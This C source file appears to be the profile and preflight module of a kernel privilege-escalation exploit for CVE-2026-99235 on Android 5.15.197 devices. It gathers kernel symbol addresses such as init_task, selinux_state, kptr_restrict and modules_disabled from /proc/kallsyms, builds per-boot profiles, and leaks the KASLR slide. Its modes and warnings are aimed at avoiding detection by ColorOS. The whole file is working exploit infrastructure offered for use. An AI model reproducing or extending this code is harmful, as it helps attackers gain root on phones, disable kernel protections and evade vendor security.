/* CVE-2026-99235 scheme profile logic: built-in scheme text, anchors,
 * symbol/import completeness, save/build/preflight and the profile commands. */
#include "profile99235.h"
#include "../engine/ksymtab.h"

int g_anch_n, g_anch_ok;
unsigned long g_anch_link[16], g_anch_size[16];

static const char *SCHEME_SYMS[] = {
	"trace_event_reg", "trace_event_reg.cfi_jt", "global_trace",
	"named_triggers", "trigger_hist_cmd", "ok_to_free_tracepoints",
};
static const char *CORE_SYMS[] = { "init_task", "selinux_state" };

static int symbol_present(const char *name)
{
	unsigned long v = 0;
	return kb_u64(name, &v) == 0 && v != 0;
}

static int scheme_symbols_ok(void)
{
	unsigned i;
	for (i = 0; i < sizeof SCHEME_SYMS / sizeof SCHEME_SYMS[0]; i++)
		if (!symbol_present(SCHEME_SYMS[i])) return 0;
	for (i = 0; i < sizeof CORE_SYMS / sizeof CORE_SYMS[0]; i++)
		if (!symbol_present(CORE_SYMS[i])) return 0;
	return 1;
}

static void anchors_reset(void)
{
	g_anch_n = 0;
	g_anch_ok = 0;
	memset(g_anch_link, 0, sizeof g_anch_link);
	memset(g_anch_size, 0, sizeof g_anch_size);
}

static void anchors_read(void)
{
	int i;
	anchors_reset();
	for (i = 0; i < ANCH_N; i++) {
		char key[32];
		const char *v;
		unsigned long al = 0, as = 0;
		snprintf(key, sizeof key, "anchor.%d", i);
		v = kb_raw(key);
		if (!v || sscanf(v, "0x%lx:0x%lx", &al, &as) != 2) continue;
		g_anch_link[i] = al;
		g_anch_size[i] = as;
		if (i + 1 > g_anch_n) g_anch_n = i + 1;
	}
	if (g_anch_n == ANCH_N) g_anch_ok = 1;
}

static int read_text_file(const char *path)
{
	FILE *f = fopen(path, "rb");
	char *buf = 0;
	size_t len = 0, cap = 0;
	int r;
	if (!f) return -1;
	for (;;) {
		size_t n;
		if (len + 4096 + 1 > cap) {
			size_t nc = cap ? cap * 2 : 8192;
			char *nb = realloc(buf, nc);
			if (!nb) { free(buf); fclose(f); return -1; }
			buf = nb;
			cap = nc;
		}
		n = fread(buf + len, 1, cap - len - 1, f);
		if (!n) break;
		len += n;
	}
	fclose(f);
	if (!buf) buf = malloc(1);
	if (!buf) return -1;
	buf[len] = 0;
	r = kb_parse_text(buf);
	free(buf);
	return r;
}

int p99235_profile_defaults(void)
{
	const struct p99235_binding *bp;
	profile_defaults();
	bp = p99235_builtin_for(g_release);
	if (!bp) {
		anchors_reset();
		return -1;
	}
	kb_parse_text(bp->text);
	anchors_read();
	return 0;
}

int p99235_load_profile(void)
{
	p99235_profile_defaults();
	if (access(g_profile, F_OK) != 0) return -1;
	kb_overlay_reset();
	if (read_text_file(g_profile) < 0) return -1;
	anchors_read();
	return scheme_symbols_ok() ? 0 : -2;
}

int p99235_syms_from_kallsyms(void)
{
	const char *kp = getenv("EK_KSYMS");
	FILE *f = fopen(kp ? kp : "/proc/kallsyms", "r");
	char line[512];
	unsigned long got[8] = { 0 };
	int i, found = 0;
	if (!f) return -1;
	while (fgets(line, sizeof line, f)) {
		char addr[32], type, name[256], extra[8];
		if (sscanf(line, "%31s %c %255s", addr, &type, name) != 3) continue;
		if (sscanf(line, "%*31s %*c %*255s %7s", extra) == 1) continue;
		for (i = 0; i < 6; i++)
			if (!strcmp(name, SCHEME_SYMS[i])) { got[i] = strtoul(addr, 0, 16); found |= 1 << i; }
		for (i = 0; i < 2; i++)
			if (!strcmp(name, CORE_SYMS[i])) { got[6 + i] = strtoul(addr, 0, 16); found |= 1 << (6 + i); }
	}
	fclose(f);
	if (found != 0xff) return -1;
	for (i = 0; i < 6; i++) {
		char v[32];
		snprintf(v, sizeof v, "0x%lx", got[i]);
		kb_set(SCHEME_SYMS[i], v);
	}
	for (i = 0; i < 2; i++) {
		char v[32];
		snprintf(v, sizeof v, "0x%lx", got[6 + i]);
		kb_set(CORE_SYMS[i], v);
	}
	kb_set_symbol_link(0);	/* values are runtime addresses for this boot */
	return 0;
}

static int write_profile_file(int link_form)
{
	FILE *f = fopen(g_profile, "w");
	int i;
	if (!f) return -1;
	if (link_form) {
		fprintf(f, "# juzi 5.15.197 link profile - regenerate after every boot\n");
		fprintf(f, "format=2\nkind=link\nrelease=%s\n", g_release);
	} else {
		fprintf(f, "# juzi 5.15.197 profile - regenerate after every reboot\n");
		fprintf(f, "release=%s\nboot_id=%s\n", g_release, g_bootid);
		if (g_have_prof_slide) fprintf(f, "slide=0x%lx\n", g_prof_slide);
	}
	if (g_vermagic[0]) fprintf(f, "vermagic=%s\n", g_vermagic);
	if (!g_helpers) fprintf(f, "helpers=0\n");
	if (g_fsuid_only) fprintf(f, "fsuid_only=1\n");
	if (g_caps_only) fprintf(f, "caps_only=1\n");
	for (i = 0; i < 6; i++) {
		const char *v = kb_raw(SCHEME_SYMS[i]);
		if (v) fprintf(f, "%s=%s\n", SCHEME_SYMS[i], v);
	}
	for (i = 0; i < 2; i++) {
		const char *v = kb_raw(CORE_SYMS[i]);
		if (v) fprintf(f, "%s=%s\n", CORE_SYMS[i], v);
	}
	if (g_anch_ok)
		for (i = 0; i < ANCH_N; i++)
			fprintf(f, "anchor.%d=0x%lx:0x%lx\n", i, g_anch_link[i], g_anch_size[i]);
	fprintf(f, "l2.kptr_restrict=0x%lx\n", L2_KPTR);
	fprintf(f, "l2.kprobe_table=0x%lx\n", L2_KPROBE_TABLE);
	fprintf(f, "l2.load_module=0x%lx\n", L2_LOAD_MODULE);
	fprintf(f, "l2.module_notify_list=0x%lx\n", L2_NOTIFY);
	fprintf(f, "l2.modules_disabled=0x%lx\n", L2_MOD_DISABLED);
	fprintf(f, "l2.modules=0x%lx\n", L2_MODULES);
	for (i = 0; i < kb_count(); i++) {
		const char *k = kb_key_at(i);
		if (k && !strncmp(k, "sym.", 4))
			fprintf(f, "%s=%s\n", k, kb_val_at(i));
	}
	fclose(f);
	return 0;
}

int p99235_save_profile(void)
{
	return write_profile_file(0);
}

int p99235_build_profile(unsigned long slide)
{
	char bid[80] = "";
	read_str_file("/proc/sys/kernel/random/boot_id", bid, sizeof bid);
	snprintf(g_bootid, sizeof g_bootid, "%s", bid);
	if (g_link_profile)
		snprintf(g_release, sizeof g_release, "%s", g_link_release);
	g_prof_slide = slide;
	g_have_prof_slide = 1;
	kb_set_symbol_link(1);
	if (write_profile_file(1)) return -1;
	return save_runtime();
}

int p99235_profile_gate(int for_mkprofile)
{
	char rel[160] = "";
	int l2n = 0, b;
	read_str_file("/proc/version", rel, sizeof rel);
	if (!g_profile_v2 && rel[0] && strstr(rel, "5.15.197-gf694bc06e61e")) return 0;
	if (kb_binding_gate(for_mkprofile)) return -1;
	if (!scheme_symbols_ok()) {
		fprintf(stderr, "PROFILE INCOMPLETE for %s: 99235 scheme symbols missing\n",
			rel[0] ? rel : g_release);
		return -1;
	}
	{
		/* anchors are required for slide leak / mkprofile */
		if (for_mkprofile) {
			if (g_anch_ok && (g_link_profile || g_have_prof_slide)) return 0;
		} else if (!g_link_profile && g_have_prof_slide) {
			return 0;
		}
	}
	for (b = 0; b < 6; b++) l2n += (g_l2_mask >> b) & 1;
	fprintf(stderr, "PROFILE INCOMPLETE for %s: l2=%d/6, imports=%d/%d, link=%d, anchors=%s, slide=%s\n",
		rel[0] ? rel : g_release, l2n, g_sym_override_n, (int)KSYM_TAB_N,
		g_link_profile, g_anch_ok ? "ok" : "missing", g_have_prof_slide ? "ok" : "missing");
	fprintf(stderr, "Select the machine-specific profile (e.g. OPPO PJW110) or import its boot.img.\n");
	return -1;
}

int p99235_preflight(void)
{
	char bid[80] = "", rel[160] = "";
	int i, loaded;
	if (p99235_load_profile() != 0 && access(g_profile, F_OK) == 0) {
		fprintf(stderr, "profile %s is incomplete\n", g_profile);
		return -1;
	}
	loaded = (access(g_profile, F_OK) == 0);
	if (g_profile_v2 || !loaded) {
		if (load_runtime() != 0) {
			if (p99235_syms_from_kallsyms() != 0) {
				fprintf(stderr, "no runtime profile at %s and /proc/kallsyms unreadable\n", g_runtime);
				fprintf(stderr, "regenerate with: juzi-spin mkprofile auto\n");
				return -1;
			}
		} else {
			profile_apply_runtime();
		}
	}
	read_str_file("/proc/sys/kernel/random/boot_id", bid, sizeof bid);
	read_str_file("/proc/version", rel, sizeof rel);
	if (bid[0] && g_bootid[0] && strcmp(bid, g_bootid)) {
		fprintf(stderr, "PROFILE IS STALE: boot_id %s != current %s\n", g_bootid, bid);
		fprintf(stderr, "regenerate with: juzi-spin mkprofile auto\n");
		return -1;
	}
	if (p99235_profile_gate(0)) return -1;
	if (getenv("EK_FSUID_ONLY")) g_fsuid_only = 1;
	if (getenv("EK_CAPS_ONLY")) g_caps_only = 1;
	if (rel[0] && !kb_builtin_for(rel) && !g_fsuid_only && !g_caps_only)
		printf("WARNING: non-vivo kernel profile without fsuid_only/caps_only; euid writes may trigger ColorOS\n");
	{
		double maxload = getenv("EK_MAXLOAD") ? atof(getenv("EK_MAXLOAD")) : 15.0;
		long maxs = getenv("EK_WAITLOAD") ? atol(getenv("EK_WAITLOAD")) : 60;
		double la = -1;
		long t0 = now_ms();
		FILE *lf = fopen("/proc/loadavg", "r");
		if (lf) { if (fscanf(lf, "%lf", &la) != 1) la = -1; fclose(lf); }
		if (la < 0) {
			printf("load: /proc/loadavg unreadable, continue\n");
		} else {
			if (!getenv("EK_WAITLOAD") && la > 25.0) maxs = 180;
			printf("load: 1min=%.2f (limit %.2f, wait<=%lds)\n", la, maxload, maxs);
			while (la > maxload && (now_ms() - t0) < maxs * 1000) {
				sleep(1);
				lf = fopen("/proc/loadavg", "r");
				if (!lf) break;
				if (fscanf(lf, "%lf", &la) != 1) la = -1;
				fclose(lf);
				if (la < 0) break;
				printf("load: 1min=%.2f\n", la);
			}
			if (la > maxload)
				printf("load: still %.2f after %lds, continuing anyway\n", la, (now_ms() - t0) / 1000);
			else
				printf("load: settled at %.2f after %.1fs\n", la, (now_ms() - t0) / 1000.0);
		}
	}
	printf("release: %s\nbuild: %s\n", rel[0] ? rel : g_release, BUILD_TAG);
	for (i = 0; i < 6; i++)
		printf("  %-24s 0x%lx\n", SCHEME_SYMS[i], kb_sym_rt(SCHEME_SYMS[i]));
	for (i = 0; i < 2; i++)
		printf("  %-24s 0x%lx\n", CORE_SYMS[i], kb_sym_rt(CORE_SYMS[i]));
	printf("profile: slide=%s extra-syms=%d helpers=%d fsuid_only=%d caps_only=%d\n",
	       g_have_prof_slide ? "set" : "builtin", g_psym_n, g_helpers,
	       g_fsuid_only, g_caps_only);
	printf("profile vermagic: %s\n", g_vermagic);
	return 0;
}

int p99235_profile_create(void)
{
	char bid[80] = "";
	p99235_profile_defaults();
	read_str_file("/proc/sys/kernel/random/boot_id", bid, sizeof bid);
	snprintf(g_bootid, sizeof g_bootid, "%s", bid);
	if (p99235_syms_from_kallsyms()) {
		fprintf(stderr, "/proc/kallsyms unreadable (need uid 0)\n");
		return 78;
	}
	if (p99235_save_profile()) {
		fprintf(stderr, "cannot write %s\n", g_profile);
		return 78;
	}
	printf("profile written\n");
	return p99235_preflight();
}

int p99235_mkprofile(int argc, char **argv)
{
	unsigned long sl;
	int loaded, use_runtime;
	loaded = p99235_load_profile();
	use_runtime = (loaded != 0) || g_profile_v2;
	if (p99235_profile_gate(1)) return 78;
	if (argc > 2 && strcmp(argv[2], "auto")) sl = strtoul(argv[2], 0, 16);
	else if (!g_ctx.ops || !g_ctx.ops->leak_slide || g_ctx.ops->leak_slide()) return 1;
	else sl = g_slide;
	if (use_runtime) {
		g_prof_slide = sl;
		g_have_prof_slide = 1;
		if (save_runtime()) {
			printf("mkprofile: cannot write %s\n", g_runtime);
			return 78;
		}
		printf("runtime profile written for slide=0x%lx\n", sl);
		return p99235_preflight();
	}
	if (p99235_build_profile(sl)) {
		printf("mkprofile: cannot write %s\n", g_profile);
		return 78;
	}
	printf("profile written for slide=0x%lx\n", sl);
	return p99235_preflight();
}
